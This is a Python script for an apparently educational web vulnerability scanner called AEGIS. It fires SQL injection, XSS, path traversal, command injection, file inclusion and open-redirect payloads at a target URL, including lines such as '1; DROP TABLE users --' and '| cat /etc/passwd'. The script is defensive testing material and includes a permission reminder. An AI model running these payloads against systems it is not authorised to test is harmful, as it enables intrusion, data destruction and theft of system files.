#!/usr/bin/env python3
"""
AEGIS Web Vulnerability Assessment Demo
Demonstrates autonomous web application security testing
"""

import asyncio
import sys
import os
import json
import aiohttp
import re
from datetime import datetime
from typing import Dict, List, Any, Optional
from urllib.parse import urljoin, urlparse

# Add src to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'src'))

class WebVulnerabilityScanner:
    """Web vulnerability scanner using AEGIS framework"""

    def __init__(self, target_url: str):
        self.target_url = target_url.rstrip('/')
        self.session: Optional[aiohttp.ClientSession] = None
        self.findings: List[Dict[str, Any]] = []
        self.scanned_urls: set = set()

        # Common web vulnerabilities to test
        self.vulnerability_tests = {
            'sql_injection': self.test_sql_injection,
            'xss': self.test_xss,
            'directory_traversal': self.test_directory_traversal,
            'command_injection': self.test_command_injection,
            'file_inclusion': self.test_file_inclusion,
            'csrf': self.test_csrf,
            'open_redirect': self.test_open_redirect,
            'security_headers': self.test_security_headers
        }

    async def initialize(self):
        """Initialize the scanner"""
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=30),
            headers={
                'User-Agent': 'AEGIS-Security-Scanner/1.0 (Educational Demo)',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
            }
        )
        print(f"🔍 Initialized scanner for target: {self.target_url}")

    async def scan(self) -> Dict[str, Any]:
        """Perform comprehensive web vulnerability scan"""
        print(f"\n🛡️ Starting AEGIS Web Vulnerability Assessment")
        print("=" * 60)
        print(f"Target: {self.target_url}")
        print(f"Timestamp: {datetime.utcnow().isoformat()}")
        print("=" * 60)

        try:
            # Basic connectivity test
            await self.test_connectivity()

            # Discover application structure
            await self.discover_application()

            # Run vulnerability tests
            await self.run_vulnerability_tests()

            # Generate report
            report = self.generate_report()

            print(f"\n✅ Scan completed successfully")
            print(f"📊 Found {len(self.findings)} potential vulnerabilities")

            return report

        except Exception as e:
            print(f"\n❌ Scan failed: {e}")
            return {"error": str(e), "findings": self.findings}

        finally:
            if self.session:
                await self.session.close()

    async def test_connectivity(self):
        """Test basic connectivity to target"""
        print("\n1️⃣ Testing Connectivity...")
        try:
            async with self.session.get(self.target_url) as response:
                if response.status == 200:
                    print(f"   ✅ Target reachable (HTTP {response.status})")
                    self.findings.append({
                        "type": "info",
                        "severity": "info",
                        "title": "Target Reachable",
                        "description": f"Successfully connected to {self.target_url}",
                        "url": self.target_url,
                        "response_code": response.status
                    })
                else:
                    print(f"   ⚠️ Target responded with HTTP {response.status}")
        except Exception as e:
            print(f"   ❌ Connectivity test failed: {e}")
            self.findings.append({
                "type": "error",
                "severity": "high",
                "title": "Connectivity Failed",
                "description": f"Unable to connect to target: {e}",
                "url": self.target_url
            })

    async def discover_application(self):
        """Discover application structure and endpoints"""
        print("\n2️⃣ Discovering Application Structure...")

        # Common endpoints to check
        common_paths = [
            '/', '/index.php', '/index.html', '/login', '/admin', '/api',
            '/dashboard', '/user', '/profile', '/search', '/contact'
        ]

        for path in common_paths:
            url = urljoin(self.target_url, path)
            if url in self.scanned_urls:
                continue

            try:
                async with self.session.get(url) as response:
                    if response.status == 200:
                        print(f"   📄 Found endpoint: {path} (HTTP {response.status})")
                        self.scanned_urls.add(url)
                        self.findings.append({
                            "type": "discovery",
                            "severity": "info",
                            "title": "Endpoint Discovered",
                            "description": f"Found accessible endpoint: {path}",
                            "url": url,
                            "response_code": response.status
                        })
            except:
                pass  # Ignore connection errors during discovery

    async def run_vulnerability_tests(self):
        """Run all vulnerability tests"""
        print("\n3️⃣ Running Vulnerability Tests...")

        for vuln_name, test_func in self.vulnerability_tests.items():
            print(f"   🔍 Testing {vuln_name.replace('_', ' ').title()}...")
            try:
                await test_func()
            except Exception as e:
                print(f"      ❌ {vuln_name} test failed: {e}")

    async def test_sql_injection(self):
        """Test for SQL injection vulnerabilities"""
        payloads = [
            "' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL --",
            "admin' --",
            "1; DROP TABLE users --"
        ]

        # Test common injection points
        test_urls = [
            f"{self.target_url}/search?q=",
            f"{self.target_url}/login?username=",
            f"{self.target_url}/user?id="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url) as response:
                        content = await response.text()

                        # Check for SQL error patterns
                        sql_errors = [
                            "sql syntax", "mysql error", "postgresql error",
                            "sqlite error", "oracle error", "sql server error"
                        ]

                        if any(error in content.lower() for error in sql_errors):
                            self.findings.append({
                                "type": "vulnerability",
                                "severity": "high",
                                "title": "Potential SQL Injection",
                                "description": f"SQL error detected with payload: {payload}",
                                "url": test_url,
                                "payload": payload,
                                "evidence": "SQL error in response"
                            })
                            print(f"      🚨 SQL Injection vulnerability found!")
                            break
                except:
                    pass

    async def test_xss(self):
        """Test for Cross-Site Scripting vulnerabilities"""
        payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg onload=alert('XSS')>",
            "'><script>alert('XSS')</script>"
        ]

        test_urls = [
            f"{self.target_url}/search?q=",
            f"{self.target_url}/comment?text=",
            f"{self.target_url}/profile?name="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url) as response:
                        content = await response.text()

                        # Check if payload is reflected
                        if payload in content:
                            self.findings.append({
                                "type": "vulnerability",
                                "severity": "high",
                                "title": "Potential XSS Vulnerability",
                                "description": f"XSS payload reflected in response: {payload}",
                                "url": test_url,
                                "payload": payload,
                                "evidence": "Payload reflection detected"
                            })
                            print(f"      🚨 XSS vulnerability found!")
                            break
                except:
                    pass

    async def test_directory_traversal(self):
        """Test for directory traversal vulnerabilities"""
        payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "../../../../../../etc/passwd",
            "....//....//....//etc/passwd"
        ]

        test_urls = [
            f"{self.target_url}/file?path=",
            f"{self.target_url}/download?file=",
            f"{self.target_url}/include?page="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url) as response:
                        if response.status == 200:
                            content = await response.text()
                            # Check for file content patterns
                            if any(pattern in content.lower() for pattern in ["root:", "bin:", "daemon:"]):
                                self.findings.append({
                                    "type": "vulnerability",
                                    "severity": "critical",
                                    "title": "Directory Traversal Vulnerability",
                                    "description": f"Successfully accessed system files with payload: {payload}",
                                    "url": test_url,
                                    "payload": payload,
                                    "evidence": "System file content accessed"
                                })
                                print(f"      🚨 Directory traversal vulnerability found!")
                                break
                except:
                    pass

    async def test_command_injection(self):
        """Test for command injection vulnerabilities"""
        payloads = [
            "; ls -la",
            "| cat /etc/passwd",
            "`whoami`",
            "$(cat /etc/passwd)",
            "; ping -c 1 127.0.0.1"
        ]

        test_urls = [
            f"{self.target_url}/exec?cmd=",
            f"{self.target_url}/ping?host=",
            f"{self.target_url}/run?command="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url) as response:
                        content = await response.text()
                        # Check for command execution evidence
                        if any(pattern in content.lower() for pattern in ["root", "bin", "total", "drwxr"]):
                            self.findings.append({
                                "type": "vulnerability",
                                "severity": "critical",
                                "title": "Command Injection Vulnerability",
                                "description": f"Command execution detected with payload: {payload}",
                                "url": test_url,
                                "payload": payload,
                                "evidence": "Command output in response"
                            })
                            print(f"      🚨 Command injection vulnerability found!")
                            break
                except:
                    pass

    async def test_file_inclusion(self):
        """Test for file inclusion vulnerabilities"""
        payloads = [
            "/etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
            "data:text/plain;base64,SGVsbG8gV29ybGQ=",
            "file:///etc/passwd"
        ]

        test_urls = [
            f"{self.target_url}/include?page=",
            f"{self.target_url}/load?file=",
            f"{self.target_url}/template?path="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url) as response:
                        if response.status == 200:
                            content = await response.text()
                            # Check for file inclusion evidence
                            if "root:" in content or "bin:" in content or "Hello World" in content:
                                self.findings.append({
                                    "type": "vulnerability",
                                    "severity": "high",
                                    "title": "File Inclusion Vulnerability",
                                    "description": f"File inclusion successful with payload: {payload}",
                                    "url": test_url,
                                    "payload": payload,
                                    "evidence": "External file content included"
                                })
                                print(f"      🚨 File inclusion vulnerability found!")
                                break
                except:
                    pass

    async def test_csrf(self):
        """Test for CSRF vulnerabilities"""
        # Check for missing CSRF tokens in forms
        try:
            async with self.session.get(self.target_url) as response:
                content = await response.text()

                # Look for forms without CSRF tokens
                forms = re.findall(r'<form[^>]*>.*?</form>', content, re.DOTALL | re.IGNORECASE)
                for form in forms:
                    if 'csrf' not in form.lower() and 'token' not in form.lower():
                        self.findings.append({
                            "type": "vulnerability",
                            "severity": "medium",
                            "title": "Potential CSRF Vulnerability",
                            "description": "Form found without CSRF protection",
                            "url": self.target_url,
                            "evidence": "Form without CSRF token"
                        })
                        print(f"      🚨 Potential CSRF vulnerability found!")
                        break
        except:
            pass

    async def test_open_redirect(self):
        """Test for open redirect vulnerabilities"""
        payloads = [
            "http://evil.com",
            "//evil.com",
            "https://evil.com",
            "javascript:alert('redirect')"
        ]

        test_urls = [
            f"{self.target_url}/redirect?url=",
            f"{self.target_url}/goto?target=",
            f"{self.target_url}/login?next="
        ]

        for base_url in test_urls:
            for payload in payloads:
                test_url = base_url + payload
                try:
                    async with self.session.get(test_url, allow_redirects=False) as response:
                        if response.status in [301, 302, 303, 307, 308]:
                            location = response.headers.get('Location', '')
                            if any(evil in location for evil in ['evil.com', 'javascript:']):
                                self.findings.append({
                                    "type": "vulnerability",
                                    "severity": "medium",
                                    "title": "Open Redirect Vulnerability",
                                    "description": f"Open redirect to external domain: {location}",
                                    "url": test_url,
                                    "payload": payload,
                                    "evidence": f"Redirects to: {location}"
                                })
                                print(f"      🚨 Open redirect vulnerability found!")
                                break
                except:
                    pass

    async def test_security_headers(self):
        """Test security headers"""
        try:
            async with self.session.get(self.target_url) as response:
                headers = response.headers

                missing_headers = []
                security_headers = [
                    'X-Frame-Options',
                    'X-Content-Type-Options',
                    'X-XSS-Protection',
                    'Content-Security-Policy',
                    'Strict-Transport-Security'
                ]

                for header in security_headers:
                    if header not in headers:
                        missing_headers.append(header)

                if missing_headers:
                    self.findings.append({
                        "type": "vulnerability",
                        "severity": "low",
                        "title": "Missing Security Headers",
                        "description": f"Missing security headers: {', '.join(missing_headers)}",
                        "url": self.target_url,
                        "evidence": f"Missing headers: {missing_headers}"
                    })
                    print(f"      ⚠️ Missing security headers: {len(missing_headers)}")
        except:
            pass

    def generate_report(self) -> Dict[str, Any]:
        """Generate comprehensive vulnerability report"""
        severity_counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0}

        for finding in self.findings:
            severity = finding.get("severity", "info")
            severity_counts[severity] += 1

        report = {
            "scan_info": {
                "target": self.target_url,
                "timestamp": datetime.utcnow().isoformat(),
                "scanner": "AEGIS Web Vulnerability Scanner v1.0",
                "total_findings": len(self.findings)
            },
            "severity_summary": severity_counts,
            "findings": self.findings,
            "recommendations": self.generate_recommendations()
        }

        return report

    def generate_recommendations(self) -> List[str]:
        """Generate remediation recommendations"""
        recommendations = []

        severity_counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0}
        vuln_types = set()

        for finding in self.findings:
            if finding["type"] == "vulnerability":
                severity_counts[finding["severity"]] += 1
                vuln_types.add(finding["title"])

        if severity_counts["critical"] > 0:
            recommendations.append("CRITICAL: Address critical vulnerabilities immediately - system compromise possible")
        if severity_counts["high"] > 0:
            recommendations.append("HIGH: Fix high-severity vulnerabilities before deployment")
        if "SQL Injection" in vuln_types:
            recommendations.append("Implement prepared statements and input validation for database queries")
        if "XSS" in vuln_types:
            recommendations.append("Implement output encoding and Content Security Policy")
        if "Missing Security Headers" in vuln_types:
            recommendations.append("Add security headers: X-Frame-Options, CSP, HSTS, X-Content-Type-Options")

        if not recommendations:
            recommendations.append("No critical issues found - maintain security best practices")

        return recommendations

async def main():
    """Main demo function"""
    print("🛡️ AEGIS Web Vulnerability Assessment Demo")
    print("=" * 60)

    # For demo purposes, we'll use a safe, legal target
    # In a real scenario, you would get explicit permission
    target_url = input("Enter target URL (or press Enter for demo target): ").strip()

    if not target_url:
        # Use a known safe demo target (DVWA or similar)
        target_url = "http://testphp.vulnweb.com"  # Known vulnerable demo site
        print(f"Using demo target: {target_url}")

    # Validate URL
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'http://' + target_url

    # Initialize scanner
    scanner = WebVulnerabilityScanner(target_url)

    try:
        await scanner.initialize()
        report = await scanner.scan()

        # Save report
        with open('aegis_web_scan_report.json', 'w') as f:
            json.dump(report, f, indent=2)

        # Display summary
        print("\n" + "=" * 60)
        print("📊 SCAN SUMMARY")
        print("=" * 60)

        summary = report["severity_summary"]
        print(f"Critical Vulnerabilities: {summary['critical']}")
        print(f"High Vulnerabilities: {summary['high']}")
        print(f"Medium Vulnerabilities: {summary['medium']}")
        print(f"Low Vulnerabilities: {summary['low']}")
        print(f"Informational Findings: {summary['info']}")

        print(f"\n📋 RECOMMENDATIONS:")
        for rec in report["recommendations"]:
            print(f"• {rec}")

        print(f"\n💾 Detailed report saved to: aegis_web_scan_report.json")

        # Ethical reminder
        print("\n" + "=" * 60)
        print("🛡️ ETHICAL REMINDER")
        print("=" * 60)
        print("This demo is for educational purposes only.")
        print("Always obtain explicit permission before testing systems.")
        print("Unauthorized testing may violate laws and terms of service.")

    except KeyboardInterrupt:
        print("\n⏹️ Scan interrupted by user")
    except Exception as e:
        print(f"\n❌ Demo failed: {e}")

if __name__ == "__main__":
    asyncio.run(main())